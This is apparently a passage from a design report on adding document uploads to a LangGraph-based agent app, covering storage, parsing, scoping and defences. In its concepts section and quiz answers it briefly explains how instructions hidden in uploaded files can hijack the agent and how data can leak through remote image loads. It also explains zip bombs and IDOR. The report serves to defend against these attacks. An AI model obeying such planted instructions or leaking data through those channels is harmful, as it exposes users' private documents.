- **Axis 6 blob-first requires bytes flowing through the API (Axis 2 e'/a).** It conflicts with presigned uploads (Axis 2 b), which force row-first. On R2 specifically there's no presigned POST, so row-first plus HeadObject verification plus GC is mandatory.
- **Axis 3 (a') in the API fits Axis 6's JSON registry, which only the API writes.** It conflicts with Axis 3 (b) Temporal parsing until Postgres exists or the worker writes a sidecar file the API treats as status.
- **Axis 4 requires Axis 3 output at a text path.** `backends/utils.py:57-59` maps `.pdf/.ppt/.pptx` to "file", so extracted text stored at `/uploads/x.pdf` would be sent as a bogus base64 binary. The path must be `/uploads/<upload_id>/<name>.md`. The server-minted id also prevents collisions with `/skills/` in the shared `files` dict (`activities.py:271-276`) and keeps client filenames out of paths.
- **Axis 4 conflicts with Axis 3 (e) and Axis 4 (d) in v1.** Raw binaries skip paging, the 20k-token cap, and the envelope (`state.py:198-201`, `filesystem.py:1925-1935`). They are allowed only behind a later explicit `view_pages` tool.
- **Axis 7 (b) must be applied per tool result, not per file.** `read_file` pages at 100 lines, so a header at the top of the file is gone on page 2 and in every `grep` hit. This is why Axis 4 uses `wrap_tool_call` middleware.
- **Axis 5 (b) requires a nullable `thread_id`.** At upload time a new chat has no thread. The attachment is bound in `_start_agent_run` (`main.py:770`), so the URL can't be `/threads/{id}/uploads`.
- **Axis 5 (b) library reuse increases Axis 7 reach.** One poisoned file reaches N threads, so Axis 7 (f) and (c) must ship **before** any library UI.
- **Axis 1 (d) conflicts with every erasure promise in Axis 5.**
- **Axis 6 (c) content-addressed layout conflicts with Axis 5 per-upload hard delete.** Keep sha256 only as a column.
- **The worker never imports `backend/`** (verified by the Axis 6 challenge). So the worker-side reader (`agent/uploads.py`, mirroring `agent/skills.py`) reads the registry read-only and resolves keys through a `storage.py` with no FastAPI imports, or through a small shared module. The worker re-filters by the identity it was given, like `seed_files` does.

**Recommended compatible set:**

| Axis | Choice |
|------|--------|
| 1 Bytes | Local disk `artifacts/uploads/<org>/<member>/<id>/{original, extracted.md}` behind `storage.py` (`put_stream/open/delete/sign`, opaque keys) |
| 2 Arrival | `POST /uploads` (auth, quota, declared size, filename → signed ticket + id) → `PUT /uploads/{id}` (no body param, streaming cap, 413) |
| 3 Parsing | Inside the PUT: a one-worker subprocess pool with a timeout; zip, page, and size caps first; pypdf / python-docx / openpyxl / python-pptx / bs4+markdownify / csv |
| 4 Model | Manifest in the prompt; seed `/uploads/<id>/<name>.md` once per thread on attach, `{path: None}` on delete or detach; deny write/edit; envelope middleware |
| 5 Scope | Member-owned row, `thread_id` nullable, `attachments` join; per-thread UI by default; promise "delete stops future reads" |
| 6 Integrity | Blob-first, one `ready` row; mkstemp + fsync + replace, write-once; startup sweep; sha256 column |
| 7 Trust | Ship first: no remote images, CSP on agent HTML, fix the closing-tag escape. Then: file checks, sanitize, per-result random-tag envelope, taint → web_search confirmation |

**What was traded to keep it compatible:**
- **Multi-host ability is deferred for uploads.** It was already deferred for the whole system. Accepted.
- **Native PDF vision is given up in v1.** A scanned PDF yields `extracted_chars=0`, and the UI warns "No text found — scanned PDF?".
- **Temporal's durability for parsing** is replaced by synchronous parsing plus a startup sweep.
- **Multi-file convenience** (one multipart request) is replaced by one PUT per file with a phone-side concurrency limit.
- **Instant delete mid-run** (which the route option would give) becomes "removed at the next run start." The route remains the upgrade.
- **Real erasure** is explicitly *not* promised; it becomes its own project.
- **Dedup** is given up.

---

## When to revisit

- **The API and worker move to different hosts, or the API runs more than one replica.** Move artifacts, checkpointer, registry, and uploads together. Axis 1 → (c), Axis 2 → (b) presigned, Axis 6 → row-first + (d) checksums, Axis 3 → (b) Temporal. Before hosting, set `ARTIFACT_SIGNING_SECRET`: it is random per process today (`main.py:274`), so links signed by one instance fail on another. Also configure proxy body buffering and size limits.
- **The Postgres slice lands.** Put uploads and attachments tables under RLS. Consider `bytea` for extracted text (Axis 6 f). Status moves out of JSON, which removes the obstacle to Temporal parsing. The postgres plan says to adopt Alembic at the second schema change (`postgres-store.md:242`); uploads is that change.
- **Many `extracted_chars=0` uploads, or users asking about charts or scans.** Add `view_pages(id, range)` (Axis 4 d), or OCR in a sandboxed service (Axis 3 d).
- **Users build a real "my files" library, or the same file is read in many threads.** Switch Axis 4 to the read-only route (b'), and consider stub-old-reads (Axis 5 g).
- **A team asks for shared files.** Axis 5 (c), only after RLS, an admin publish gate, and a cross-tenant leak test.
- **`GraphRecursionError` on upload-heavy runs, or total corpus per thread approaching ~1M tokens.** Add upload-time outlines and larger read limits, then RAG (Axis 4 c).
- **Files over ~50 MB, or complaints about failed mobile uploads.** Resumable uploads (Axis 2 c).
- **Public signups (hostile multi-tenant).** Sandboxed parsing service (Axis 3 d); possibly a classifier badge (Axis 7 g).
- **An erasure or compliance request.** A run-scoped purge of checkpoint (`adelete_thread`), events JSONL, run artifacts, and registry entries.
- **deepagents ≥ 0.7.21** (adds `offload_binary_content`) or code execution enabled. Re-check Axis 4 (d) and (f).

---

## Unresolved

These need a decision from you, or evidence nobody gathered:

1. **Limits.** Is 25 MB per file right? What per-org total bytes and per-thread attachment count do you want (styled on `RUN_QUOTA_PER_ORG_PER_DAY`, `main.py:316`)?
2. **Deletion promise.** Is "delete stops future reads, but past conversation turns keep what the agent already read" acceptable? Or do you need real erasure, which means wiping every conversation that read the file?
3. **Library UI in v1?** The schema supports it either way. Is the first UI only "attach in chat", or also a "My files" list on the phone?
4. **Hosting target.** S3, R2, or Supabase decides presigned PUT vs POST, and therefore how the size cap is enforced later.
5. **Scanned PDFs.** Is "No text found" good enough for v1, or is native PDF viewing a launch requirement?
6. **Sending documents to Google.** Anything the agent reads goes to Gemini under Google's retention. Is that acceptable for the documents your users will upload?
7. **Friction.** Will you accept a confirmation step before `web_search` in runs that read an upload?
8. **Unverified facts to test before building:**
   - pypdf extraction quality on your real files, and pypdfium2 as an alternative.
   - That `python-docx` keeps `resolve_entities=False`.
   - Gemini 3.6 Flash's context window and per-page cost.
   - nginx defaults (recalled from memory).
   - That `FilesystemPermission` deny on `/uploads/**` also blocks `write_file` creating new files there (contract test).

---

## Concepts to learn

1. **Virtual filesystem and checkpointer.** The agent's "files" are not on disk. They are a dictionary inside the agent's state, which LangGraph saves (checkpoints) after each step so a thread can resume. Anything you seed there, and anything the agent reads into its messages, becomes part of that saved history.
2. **Delta channel.** Instead of saving the whole state every step, LangGraph saves only the change (the "delta") and writes a full snapshot every 50 changes. That's why seeding a file once is cheap, while each read result, which becomes a message, is the real storage cost.
3. **Auth before body.** A web server can read a request's headers before its body. If your route declares no body parameter, FastAPI checks the token first and you can stop an attacker before they make you store gigabytes. Declaring `UploadFile` makes FastAPI read the whole body first.
4. **Presigned URL.** A temporary link, signed with your storage secret, that lets a client upload or download one specific object directly from the bucket without going through your API. The signature is the permission, so your API must check ownership again when the client reports "done".
5. **Visibility invariant and orphans.** Bytes and metadata live in two systems, so you can't update both atomically (all or nothing). Instead you guarantee that anything marked `ready` is complete. A crash can leave stray pieces (orphans), and a sweep job cleans them up.
6. **Zip bomb.** DOCX, XLSX, and PPTX are zip files. A tiny zip can expand to gigabytes. Check the declared sizes, compression ratios, and member counts with `zipfile` before any parser opens it.
7. **Prompt injection and the lethal trifecta.** Text inside a document can contain instructions the model might follow. The danger peaks when one agent has private data, reads untrusted content, and can send data out (for example by loading an image URL). Removing the outbound channel is the most reliable fix, because it works even after the model has been fooled.
8. **IDOR → 404.** IDOR (insecure direct object reference) means guessing someone else's id to read their object. Answering "not found" for both missing and not-yours objects avoids even revealing that the object exists.

---

## Test yourself

1. Why can't the upload endpoint simply be `POST /threads/{thread_id}/uploads`?
2. Extracted text from `deck.pptx` is stored at `/uploads/abc123/deck.pptx`. What goes wrong, and what's the fix?
3. Your teammate says "Seeding uploads into the virtual filesystem will bloat the checkpoint; use a route instead." What does the measurement say, and what is the real difference between seeding and a route?
4. Why is "blob first, then one ready row" correct today but wrong once the app uses presigned uploads to R2?
5. Of the four trust layers that ship, why is "close outbound channels" ranked above "wrap uploads in an untrusted envelope"?

---

## Sources

**Repo files (DeepAgent):**
- `backend/main.py`: 57-62 (CORS), 65 (ARTIFACT_BASE), 67, 85 (event logs), 150-163 (`_save_registry`, fixed tmp name at 158), 185-207 (`.corrupt` handling), 271-307 / 278-320 (artifact signing and realpath containment), 274 (per-process signing key), 316 (run quota), 416 (mint-time ownership), 425-468 and 442-453 / 449-452 (artifact serving, bare HTMLResponse), 531-535 (DELETE /threads keeps runs/events/artifacts), 686 (StartRunBody), 762-767, 770, 783 (thread minting), 891 (`_recover_running_runs`), 1058 (uvicorn run)
- `backend/store.py`: 84 (Identity), 97 (`_owned`), 104 (`_skill_visible`), 117 (`_stamp`), 127-134 / 129, 413 (atomic save, fixed tmp), 305 (`owns_thread`), 332 (soft_delete), 485, 494-516, 583 (skills install/review/delete)
- `backend/auth.py`: 157 (`get_principal`), 185 (`reverify_network`), 239 (`require_role`)
- `backend/storage.py` (empty seam); `backend/claim_legacy.py:39`
- `temporal/workflows.py`: 20-35, 32-33; `temporal/activities.py`: 107, 113-117, 138-143 (`label=input.user_message` at 141), 150-155 (AsyncSqliteSaver), 228, 238-279 / 271-276 (skills seeding), 330, 475; `temporal/worker.py`
- `agent/core.py`: 13, 60, 79; `agent/tools.py`: 99-123 (`_wrap_untrusted`, escape at 114-122), 230 (`generate_html`), 262; `agent/skills.py`: 17-20, 33-37, 228, 245-285
- `frontend/src/net/api.ts:13-19`; `frontend/src/components/blocks/TextBlock.tsx`; `frontend/src/components/blocks/ArtifactBlock.tsx:124,163`; `frontend/node_modules/hast-util-sanitize/lib/schema.js:43,145`
- `docs/ARCHITECTURE_SNAPSHOT.md:44`; `docs/ARCHITECTURE.md:216-221, 341, 344`; `docs/HISTORY.md:26-29, 318-330`; `docs/AUTH.md:61, 154, 307` and "Known limits"; `docs/plans/postgres-store.md:84, 241, 242`; `start.bat`
- Live data: `artifacts/.checkpoints.sqlite` (read-only measurement: messages writes 2.78 MB, files writes 0.29 MB, 42 file writes, largest row 83 KB)

**Installed libraries (.venv):**
- deepagents 0.7.8:
  - `graph.py:70-73` (messages DeltaChannel, re-verified by the judge), 277 (`permissions`), 753
  - `middleware/filesystem.py`: 191, 199, 206-209, 231-233, 384, 891, 1045-1062, 1069, 1486, 1497, 1626, 1757, 1843, 1922-1936, 1963, 3236-3292
  - `backends/utils.py`: 30-59, 57-59, 74, 318, 682-698
  - `backends/state.py`: 174-203, 198-201, 205-219, 329
  - `backends/composite.py`: 147-177, 180-204
  - `backends/protocol.py`: 629-718
- langgraph 1.2.11: `channels/delta.py` (25-62, 193-201); `pregel/_checkpoint.py:50-70, 190-205`; `pregel/_loop.py:1018-1030`
- langgraph-checkpoint-sqlite 3.1.1: `aio.py:533, 602`
- langchain: `agents/middleware/types.py:674` (`wrap_tool_call`, re-verified by the judge)
- langchain-google-genai 4.3.5: `data/_profiles.py:671`; `chat_models.py:795-835`
- fastapi 0.141.1: `routing.py:425-488`; `dependencies/utils.py:88, 147-154`
- starlette 1.6.0: `formparsers.py:146-238`; `requests.py:268-310`; `datastructures.py:415-470`
- uvicorn 0.52.4: `protocols/http/h11_impl.py:271-272, 521-523, 528-533`; `flow_control.py:7`
- python-pptx: `pptx/oxml/__init__.py:21`; `pptx/opc/serialized.py:194`
- openpyxl 3.1.5 with defusedxml 0.7.1

**URLs:**
- Temporal: https://docs.temporal.io/troubleshooting/blob-size-limit-error ; https://docs.temporal.io/develop/python/python-sdk-sync-vs-async ; https://docs.temporal.io/cloud/limits
- PostgreSQL: https://www.postgresql.org/docs/current/lo-intro.html ; https://www.postgresql.org/docs/current/datatype-binary.html
- AWS S3 and boto3: https://docs.aws.amazon.com/boto3/latest/guide/s3-presigned-urls.html ; https://docs.aws.amazon.com/AmazonS3/latest/userguide/qfacts.html ; https://docs.aws.amazon.com/AmazonS3/latest/userguide/checking-object-integrity-upload.html ; https://docs.aws.amazon.com/AmazonS3/latest/userguide/Welcome.html#ConsistencyModel ; https://docs.aws.amazon.com/AmazonS3/latest/userguide/conditional-writes.html ; https://docs.aws.amazon.com/AmazonS3/latest/userguide/mpu-abort-incomplete-mpu-lifecycle-config.html
- Cloudflare R2: https://developers.cloudflare.com/r2/pricing/ ; https://developers.cloudflare.com/r2/api/s3/presigned-urls/
- Supabase: https://supabase.com/docs/guides/storage/s3/compatibility ; https://supabase.com/docs/guides/storage/security/access-control
- Gemini: https://ai.google.dev/gemini-api/docs/files ; https://ai.google.dev/gemini-api/docs/document-processing
- MinIO: https://github.com/minio/minio ; https://www.infoq.com/news/2025/12/minio-s3-api-alternatives/
- FastAPI and tus: https://fastapi.tiangolo.com/tutorial/request-files/ ; https://tus.io/protocols/resumable-upload
- Python and Windows: https://docs.python.org/3/library/os.html#os.replace ; https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-movefileexw
- Content addressing and Active Storage: https://git-scm.com/book/en/v2/Git-Internals-Git-Objects ; https://docs.ipfs.tech/concepts/content-addressing/ ; https://guides.rubyonrails.org/active_storage_overview.html
- markitdown: https://github.com/microsoft/markitdown
- Advisories: osv.dev GHSA-7hfw-26vp-jp8m, GHSA-9mvc-8737-8j8h, CVE-2026-27888, GHSA-7gw9-cf7v-778f (pypdf); CVE-2025-64512 (pdfminer.six); CVE-2025-32711 (EchoLeak)
- Vendor help pages: https://support.claude.com/en/articles/11473015 ; https://support.claude.com/en/articles/9519177 ; https://support.google.com/notebooklm/answer/16269187 ; https://help.openai.com/en/articles/8555545 ; https://help.openai.com/en/articles/8983778 ; https://developers.notion.com/docs/working-with-files ; https://help.glean.com
- Other model and agent docs: https://developers.openai.com/api/docs/guides/pdf-files ; https://docs.anthropic.com/en/docs/build-with-claude/files ; https://docs.langchain.com/oss/python/deepagents/backends ; https://simonwillison.net/2024/Jun/25/claude-projects ; https://pypi.org/project/uploadthing.py/0.3.1 ; https://arxiv.org/pdf/2501.17887
- Security: https://genai.owasp.org/llmrisk/llm01-prompt-injection/ ; https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html ; https://learn.microsoft.com/en-us/azure/ai-services/content-safety/concepts/jailbreak-detection ; https://docs.clamav.net
- Papers: https://arxiv.org/abs/2403.14720 (Spotlighting; numbers recalled from memory) ; https://arxiv.org/abs/2302.12173 ; https://arxiv.org/abs/2503.18813 ; https://arxiv.org/abs/2506.08837
- Incident reports: https://hackread.com/agentflayer-0-click-exploit-chatgpt-connectors-steal-data/ ; https://thehackernews.com/2025/06/zero-click-ai-vulnerability-exposes.html

---

## Answers

1. A new chat has no `thread_id` when the user attaches a file. The id is minted only when the first message starts a run (`main.py:770,783`). So an upload must exist on its own, owned by the member with `thread_id` empty, and be bound to the thread when the run starts.
2. deepagents maps `.pptx` (and `.pdf`, `.ppt`) to the binary "file" type (`backends/utils.py:57-59`). `read_file` would send your text as a bogus base64 file, whole, with no paging and no envelope. Store it at a text path such as `/uploads/abc123/deck.pptx.md`.
3. Measured: writes to `messages` were 2.78 MB against 0.29 MB for `files`, because delta channels snapshot only every 50 writes. Bloat is mostly what the agent *reads*, and that is the same under both designs. The real differences are where the envelope is applied (per result either way) and topology: a route reads live from storage, which suits several hosts, a big library, and instant delete.
4. When bytes stream through the API, the server can finish writing and verifying the bytes before it creates the row, so a `ready` row never points at missing bytes. With presigned uploads the server never sees the bytes arrive, so it must first record a `pending` row (intent), then verify with HeadObject, then mark it `ready`. R2 can't cap size at signing time because it has no presigned POST, which makes that verify step and the orphan sweep mandatory.
5. Wrapping only *lowers the odds* that the model obeys hidden instructions; a determined injection can still succeed. Closing outbound channels (no remote images, `connect-src 'none'` on agent HTML, confirming web searches) stops the data from *leaving* even after the model is fooled. It also fixes leaks that exist today for web results.
